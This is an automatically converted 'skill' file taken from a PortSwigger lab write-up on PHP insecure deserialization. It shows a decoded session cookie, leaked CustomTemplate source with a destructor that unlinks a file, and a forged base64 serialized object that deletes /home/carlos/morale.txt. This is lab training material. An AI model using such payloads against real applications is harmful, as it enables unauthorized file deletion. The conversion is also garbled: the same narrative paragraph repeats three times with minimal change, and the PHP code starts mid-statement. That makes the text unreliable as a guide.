---
id: challenge-arbitrary-object-injection-in-php-03db3d
name: Arbitrary object injection in PHP
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Arbitrary object injection in PHP! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [arbitrary object injection in php, deserialization, unknown, arbitrary, object, injection, php]
tools: [burpsuite, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-c277f5e51eee
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Arbitrary object injection in PHP

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-c277f5e51eee.json` (`TECH-6E3EB6E9B5263679`)
**Source validation:** `imported`

## When to use

- Arbitrary object injection in PHP
- deserialization
- Unknown

## Steps

### 1. Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy Documented artifact: Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ6eTlwcGwxMXF0c3FpZWR6N2h3bWZiamR3eWdlcDUxZiI7fQ==

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Serialized: string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}" [+] Base64 encoded: TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

### 2. Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# echo 'Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ6eTlwcGwxMXF0c3FpZWR6N2h3bWZiamR3eWdlcDUxZiI7fQ==' | base64 -d O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"zy9ppl11qtsqiedz7hwmfbjdwygep51f";}

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Serialized: string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}" [+] Base64 encoded: TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

### 3. Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy

```bash
template_file_path = $template_file_path;
        $this->lock_file_path = $template_file_path . ".lock";
    }

    private function isTemplateLocked() {
        return file_exists($this->lock_file_path);
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lock_file_path, "") === false) {
                throw new Exception("Could not write to " . $this->lock_file_path);
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
}

?>
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Serialized: string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}" [+] Base64 encoded: TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
